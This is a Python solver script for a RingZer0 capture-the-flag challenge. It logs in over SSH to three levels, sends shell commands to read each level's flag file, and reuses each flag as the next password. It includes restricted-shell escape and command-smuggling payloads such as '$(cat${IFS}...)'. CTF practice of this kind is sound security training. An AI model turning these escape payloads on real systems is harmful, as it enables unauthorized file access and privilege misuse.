#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
LEVELS = [
    (1, 10218, "level1", "level1"),
    (2, 10219, "level2", None),
    (3, 10220, "level3", None),
]
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_{}-]+")


def read_some(chan, timeout=0.8):
    end = time.time() + timeout
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def send(chan, line, delay=0.8):
    chan.send(line + "\n")
    return read_some(chan, delay)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    return client, chan


def solve_level(level, port, user, password, nonce):
    client, chan = connect(port, user, password)
    transcript = [read_some(chan, 1.5)]

    if level == 1:
        commands = [
            "id",
            "pwd",
            "echo $0",
            "cat /home/%s/flag.txt" % user,
            "bash",
            "{ printf 'NONCE=%s\\n'; cat /home/%s/flag.txt; printf '\\nENDLEVEL=%d\\n'; } >&2"
            % (nonce, user, level),
            "exit",
        ]
    elif level == 2:
        commands = [
            "id",
            "$(cat${IFS}/home/%s/flag.txt)" % user,
        ]
    else:
        commands = [
            "id",
            "pwd",
            "echo $0",
            "cat /home/%s/flag.txt" % user,
            "bash",
            "{ printf 'NONCE=%s\\n'; cat /home/%s/flag.txt; printf '\\nENDLEVEL=%d\\n'; } >&2"
            % (nonce, user, level),
            "exit",
        ]
    for cmd in commands:
        out = send(chan, cmd, 1.0)
        transcript.append("\n$ %s\n%s" % (cmd, out))
        if chan.closed:
            break

    try:
        chan.close()
    finally:
        client.close()

    text = "".join(transcript)
    flags = FLAG_RE.findall(text)
    return text, flags[-1] if flags else None


def main():
    nonce = os.environ.get("NONCE", "manual")
    password = None
    found = []
    full = []
    for level, port, user, configured_password in LEVELS:
        if configured_password is not None:
            password = configured_password
        if not password:
            print("missing password before level", level, file=sys.stderr)
            return 2
        text, flag = solve_level(level, port, user, password, nonce)
        full.append("\n===== LEVEL %d TRANSCRIPT =====\n%s" % (level, text))
        if not flag:
            sys.stdout.write("".join(full))
            print("\nNO_FLAG_LEVEL=%d" % level)
            return 1
        found.append((level, flag))
        password = flag

    sys.stdout.write("".join(full))
    for level, flag in found:
        print("LEVEL%d_FLAG=%s" % (level, flag))
    print("NONCE_SEEN=%s" % nonce)
    print("FINAL_FLAG=%s" % found[-1][1])
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
